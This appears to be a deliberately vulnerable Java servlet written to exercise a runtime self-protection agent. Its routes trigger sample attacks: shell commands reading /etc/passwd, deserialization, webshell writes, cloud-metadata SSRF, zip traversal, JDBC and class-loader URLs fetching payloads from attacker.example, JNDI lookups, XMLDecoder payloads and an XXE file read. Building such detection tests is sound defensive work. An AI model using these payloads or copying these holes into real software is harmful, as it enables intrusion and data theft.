package io.ohmyrasp.playground.java8;

import java.beans.XMLDecoder;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.io.StringReader;
import java.lang.management.ManagementFactory;
import java.net.URI;
import java.net.URL;
import java.net.URLClassLoader;
import java.rmi.server.RMIClassLoader;
import java.sql.DriverManager;
import java.sql.SQLException;
import java.util.Arrays;
import java.util.HashMap;
import java.util.Map;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;
import java.util.zip.ZipOutputStream;
import javax.management.MBeanServer;
import javax.management.ObjectName;
import javax.management.StandardMBean;
import javax.naming.InitialContext;
import javax.naming.NamingException;
import javax.script.ScriptEngine;
import javax.script.ScriptEngineManager;
import javax.script.ScriptException;
import javax.security.auth.login.AppConfigurationEntry;
import javax.servlet.ServletException;
import javax.servlet.annotation.MultipartConfig;
import javax.servlet.annotation.WebServlet;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import javax.servlet.http.Part;
import javax.xml.XMLConstants;
import javax.xml.parsers.DocumentBuilderFactory;
import javax.xml.parsers.ParserConfigurationException;
import javax.tools.JavaCompiler;
import javax.tools.SimpleJavaFileObject;
import javax.tools.ToolProvider;
import org.xml.sax.InputSource;
import org.xml.sax.SAXException;

@WebServlet(urlPatterns = "/rasp/*")
@MultipartConfig
public final class Java8VulnerableServlet extends HttpServlet {
  @Override
  protected void doGet(HttpServletRequest request, HttpServletResponse response)
      throws ServletException, IOException {
    try {
      route(request, response);
    } catch (IOException exception) {
      throw exception;
    } catch (ServletException exception) {
      throw exception;
    } catch (Exception exception) {
      throw new ServletException(exception);
    }
  }

  @Override
  protected void doPost(HttpServletRequest request, HttpServletResponse response)
      throws ServletException, IOException {
    doGet(request, response);
  }

  private static void route(HttpServletRequest request, HttpServletResponse response) throws Exception {
    String path = request.getPathInfo() == null ? "/" : request.getPathInfo();
    if ("/health".equals(path)) {
      send(response, "ok");
      return;
    }
    if ("/java8/normal".equals(path)) {
      runSafeCommand();
      parseXml("<root>safe</root>");
      send(response, "normal ok");
      return;
    }
    if ("/java8/command".equals(path)) {
      Process process = new ProcessBuilder("sh", "-c", "cat /etc/passwd").start();
      process.waitFor();
      send(response, "command attempted");
      return;
    }
    if ("/java8/command-shell".equals(path)) {
      String join = request.getParameter("join");
      if (join != null && !"&&".equals(join) && !"||".equals(join)) {
        response.sendError(HttpServletResponse.SC_BAD_REQUEST);
        return;
      }
      String program = "true " + (join == null ? ";" : join) + " false";
      Process process = new ProcessBuilder("sh", "-c", program).start();
      process.waitFor();
      send(response, "command shell attempted " + process.exitValue());
      return;
    }
    if ("/java8/deserialization".equals(path)) {
      Class<?> type = Class.forName("com.sun.rowset.JdbcRowSetImpl");
      Object value = type.newInstance();
      deserialize(serialize(value));
      send(response, "deserialization attempted");
      return;
    }
    if ("/java8/file-read".equals(path)) {
      FileInputStream input = new FileInputStream("/etc/passwd");
      input.close();
      send(response, "file read attempted");
      return;
    }
    if ("/java8/file-write".equals(path)) {
      File dir = new File("/tmp/webapps/ROOT");
      if (!dir.exists() && !dir.mkdirs()) {
        throw new IOException("could not create test webroot");
      }
      FileOutputStream output = new FileOutputStream(new File(dir, "shell.jsp"));
      output.write("<% out.println(\"ok\"); %>".getBytes("UTF-8"));
      output.close();
      send(response, "file write attempted");
      return;
    }
    if ("/java8/plugin/add".equals(path)) {
      int files = 0;
      for (Part part : request.getParts()) {
        if (part.getSubmittedFileName() != null) {
          files++;
        }
      }
      send(response, "upload attempted " + files);
      return;
    }
    if ("/java8/ssrf-metadata".equals(path)) {
      new URL("http://169.254.169.254/latest/meta-data/").openConnection();
      send(response, "metadata connection configured");
      return;
    }
    if ("/java8/ssrf-loopback".equals(path)) {
      String targetPath = request.getParameter("path");
      if (targetPath == null) targetPath = "/admin/weekly-report";
      if (!"/admin/weekly-report".equals(targetPath)) {
        response.sendError(400);
        return;
      }
      try (java.net.ServerSocket receiver = new java.net.ServerSocket(0, 1, java.net.InetAddress.getByName("127.0.0.1"))) {
        URL target = new URL("http", "127.0.0.1", receiver.getLocalPort(), targetPath);
        java.net.HttpURLConnection connection = (java.net.HttpURLConnection) target.openConnection(java.net.Proxy.NO_PROXY);
        connection.setConnectTimeout(1000);
        try {
          connection.connect();
        } finally {
          connection.disconnect();
        }
      }
      send(response, "ssrf loopback attempted");
      return;
    }
    if ("/java8/archive-traversal".equals(path)) {
      File target = File.createTempFile("ohmyrasp-archive-member-", ".txt");
      try {
        extractToMemberName(zip(target.getAbsolutePath()));
      } finally {
        java.nio.file.Files.deleteIfExists(target.toPath());
      }
      send(response, "archive traversal attempted");
      return;
    }
    if ("/java8/jdbc-h2".equals(path)) {
      try {
        DriverManager.getConnection("jdbc:h2:mem:test;INIT=RUNSCRIPT FROM 'http://127.0.0.1/poc.sql'");
      } catch (SQLException expected) {
        send(response, "jdbc h2 attempted");
        return;
      }
      send(response, "jdbc h2 completed");
      return;
    }
    if ("/java8/jdbc-derby".equals(path)) {
      try {
        DriverManager.getConnection(
            "jdbc:derby:memory:test;create=true;init=CALL SQLJ.INSTALL_JAR('http://127.0.0.1/payload.jar','APP.PAYLOAD',0)");
      } catch (SQLException expected) {
        send(response, "jdbc derby attempted");
        return;
      }
      send(response, "jdbc derby completed");
      return;
    }
    if ("/java8/jdbc-mysql".equals(path)) {
      try {
        DriverManager.getConnection(
            "jdbc:mysql://attacker.example:3308/test?autoDeserialize=true&statementInterceptors=com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor");
      } catch (SQLException expected) {
        send(response, "jdbc mysql attempted");
        return;
      }
      send(response, "jdbc mysql completed");
      return;
    }
    if ("/java8/classloader".equals(path)) {
      URLClassLoader loader =
          new URLClassLoader(new URL[] {new URL("http://attacker.example/evil.jar")});
      loader.close();
      send(response, "classloader attempted");
      return;
    }
    if ("/java8/rmi-classloader".equals(path)) {
      Class<?> type = RMIClassLoader.loadClass(
          "https://reports.invalid/catalog/", "java.lang.String", Java8VulnerableServlet.class.getClassLoader());
      send(response, "local-rmi-class=" + type.getName());
      return;
    }
    if ("/java8/script".equals(path)) {
      ScriptEngine engine = scriptEngine();
      engine.eval("Java.type('java.lang.Runtime').getRuntime().exec('id')");
      send(response, "script attempted");
      return;
    }
    if ("/java8/compile".equals(path)) {
      compile(
          "EvilCompile",
          "public class EvilCompile { void run() throws Exception { java.lang.Runtime.getRuntime().exec(\"id\"); } }");
      send(response, "compile attempted");
      return;
    }
    if ("/java8/jaas".equals(path)) {
      Map<String, String> options = new HashMap<String, String>();
      options.put("user.provider.url", "ldap://java-chains:50389/x");
      options.put("useFirstPass", "true");
      new AppConfigurationEntry(
          "com.sun.security.auth.module.JndiLoginModule",
          AppConfigurationEntry.LoginModuleControlFlag.REQUIRED,
          options);
      send(response, "jaas attempted");
      return;
    }
    if ("/java8/jmx-remote-config".equals(path)) {
      invokeJmx(
          "addNetworkConnector",
          new Object[] {"static:(vm://evil?brokerConfig=xbean:http://attacker.example/poc.xml)"},
          new String[] {String.class.getName()});
      send(response, "jmx remote config attempted");
      return;
    }
    if ("/java8/jmx-file-write".equals(path)) {
      invokeJmx(
          "copyTo",
          new Object[] {"/opt/activemq/webapps/admin/shelljfr.jsp"},
          new String[] {String.class.getName()});
      send(response, "jmx file write attempted");
      return;
    }
    if ("/java8/xml-decoder-runtime".equals(path)) {
      try {
        decodeXml(xmlDecoderRuntimePayload());
      } catch (ArrayIndexOutOfBoundsException expected) {
        // XMLDecoder can finish the side-effecting object graph and then find no root object.
      }
      send(response, "xml decoder runtime attempted");
      return;
    }
    if ("/java8/xml-decoder-webshell".equals(path)) {
      try {
        decodeXml(xmlDecoderWebshellPayload());
      } catch (ArrayIndexOutOfBoundsException expected) {
        // XMLDecoder can finish the side-effecting object graph and then find no root object.
      }
      send(response, "xml decoder webshell attempted");
      return;
    }
    if ("/java8/jndi".equals(path)) {
      System.setProperty("com.sun.jndi.ldap.connect.timeout", "200");
      System.setProperty("com.sun.jndi.ldap.read.timeout", "200");
      try {
        new InitialContext().lookup("ldap://127.0.0.1:1389/Exploit");
      } catch (NamingException expected) {
        send(response, "jndi attempted");
        return;
      }
      send(response, "jndi lookup completed");
      return;
    }
    if ("/java8/typed-payload".equals(path)) {
      String argumentCollection = request.getParameter("argumentCollection");
      send(
          response,
          "typed payload attempted "
              + String.valueOf(argumentCollection == null ? 0 : argumentCollection.length()));
      return;
    }
    if ("/java8/xxe-file".equals(path)) {
      parseXml(
          "<?xml version=\"1.0\"?>"
              + "<!DOCTYPE root [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>"
              + "<root>&xxe;</root>");
      send(response, "xxe attempted");
      return;
    }
    response.setStatus(HttpServletResponse.SC_NOT_FOUND);
    send(response, "not found");
  }

  private static void runSafeCommand() throws IOException, InterruptedException {
    Process process = new ProcessBuilder("/bin/true").start();
    process.waitFor();
  }

  /** A ZIP in memory whose only member has the given name. */
  private static byte[] zip(String member) throws IOException {
    ByteArrayOutputStream archive = new ByteArrayOutputStream();
    try (ZipOutputStream output = new ZipOutputStream(archive)) {
      output.putNextEntry(new ZipEntry(member));
      output.write(1);
      output.closeEntry();
    }
    return archive.toByteArray();
  }

  /** Writes the only member to the path that its name gives, as an extractor without a path check does. */
  private static void extractToMemberName(byte[] archive) throws IOException {
    try (ZipInputStream input = new ZipInputStream(new ByteArrayInputStream(archive));
        FileOutputStream output = new FileOutputStream(input.getNextEntry().getName())) {
      output.write(input.read());
    }
  }

  private static byte[] serialize(Object value) throws IOException {
    ByteArrayOutputStream bytes = new ByteArrayOutputStream();
    ObjectOutputStream output = new ObjectOutputStream(bytes);
    output.writeObject(value);
    output.close();
    return bytes.toByteArray();
  }

  private static Object deserialize(byte[] bytes) throws IOException, ClassNotFoundException {
    ObjectInputStream input = new ObjectInputStream(new ByteArrayInputStream(bytes));
    try {
      return input.readObject();
    } finally {
      input.close();
    }
  }

  private static ScriptEngine scriptEngine() {
    ScriptEngine engine = new ScriptEngineManager().getEngineByName("JavaScript");
    if (engine == null) {
      throw new IllegalStateException("JavaScript engine unavailable");
    }
    return engine;
  }

  private static void compile(String className, String source) {
    JavaCompiler compiler = ToolProvider.getSystemJavaCompiler();
    if (compiler == null) {
      throw new IllegalStateException("Java compiler unavailable");
    }
    JavaCompiler.CompilationTask task =
        compiler.getTask(
            null,
            null,
            null,
            Arrays.asList("-d", "/tmp"),
            null,
            Arrays.asList(new StringJavaSource(className, source)));
    task.call();
  }

  private static void invokeJmx(String operation, Object[] arguments, String[] signatures)
      throws Exception {
    MBeanServer server = ManagementFactory.getPlatformMBeanServer();
    ObjectName name =
        new ObjectName("ohmyrasp.java8:type=ServletBroker,name=n" + System.nanoTime());
    StandardMBean mbean = new StandardMBean(new ServletBroker(), ServletBrokerMBean.class);
    server.registerMBean(mbean, name);
    try {
      server.invoke(name, operation, arguments, signatures);
    } finally {
      if (server.isRegistered(name)) {
        server.unregisterMBean(name);
      }
    }
  }

  private static Object decodeXml(String payload) {
    XMLDecoder decoder = new XMLDecoder(new ByteArrayInputStream(payload.getBytes()));
    Object value = decoder.readObject();
    decoder.close();
    return value;
  }

  private static String xmlDecoderRuntimePayload() {
    return "<java version=\"1.8.0\" class=\"java.beans.XMLDecoder\">"
        + "<void class=\"java.lang.ProcessBuilder\">"
        + "<array class=\"java.lang.String\" length=\"3\">"
        + "<void index=\"0\"><string>sh</string></void>"
        + "<void index=\"1\"><string>-c</string></void>"
        + "<void index=\"2\"><string>id</string></void>"
        + "</array>"
        + "<void method=\"start\"/>"
        + "</void>"
        + "</java>";
  }

  private static String xmlDecoderWebshellPayload() {
    return "<java version=\"1.8.0\" class=\"java.beans.XMLDecoder\">"
        + "<object class=\"java.io.PrintWriter\">"
        + "<string>/tmp/webapps/ROOT/shell.jsp</string>"
        + "</object>"
        + "</java>";
  }

  private static void parseXml(String xml)
      throws ParserConfigurationException, IOException, SAXException {
    DocumentBuilderFactory factory = DocumentBuilderFactory.newInstance();
    factory.setNamespaceAware(true);
    factory.setExpandEntityReferences(true);
    factory.setFeature("http://xml.org/sax/features/external-general-entities", true);
    factory.setFeature("http://xml.org/sax/features/external-parameter-entities", true);
    factory.setAttribute(XMLConstants.ACCESS_EXTERNAL_DTD, "all");
    factory.setAttribute(XMLConstants.ACCESS_EXTERNAL_SCHEMA, "all");
    factory.newDocumentBuilder().parse(new InputSource(new StringReader(xml)));
  }

  private static void send(HttpServletResponse response, String text) throws IOException {
    response.setContentType("text/plain;charset=UTF-8");
    response.getWriter().println(text);
  }

  public interface ServletBrokerMBean {
    String addNetworkConnector(String value);

    String copyTo(String path);
  }

  public static final class ServletBroker implements ServletBrokerMBean {
    @Override
    public String addNetworkConnector(String value) {
      return value;
    }

    @Override
    public String copyTo(String path) {
      return path;
    }
  }

  private static final class StringJavaSource extends SimpleJavaFileObject {
    private final String source;

    StringJavaSource(String className, String source) {
      super(URI.create("string:///" + className + ".java"), Kind.SOURCE);
      this.source = source;
    }

    @Override
    public CharSequence getCharContent(boolean ignoreEncodingErrors) {
      return source;
    }
  }
}
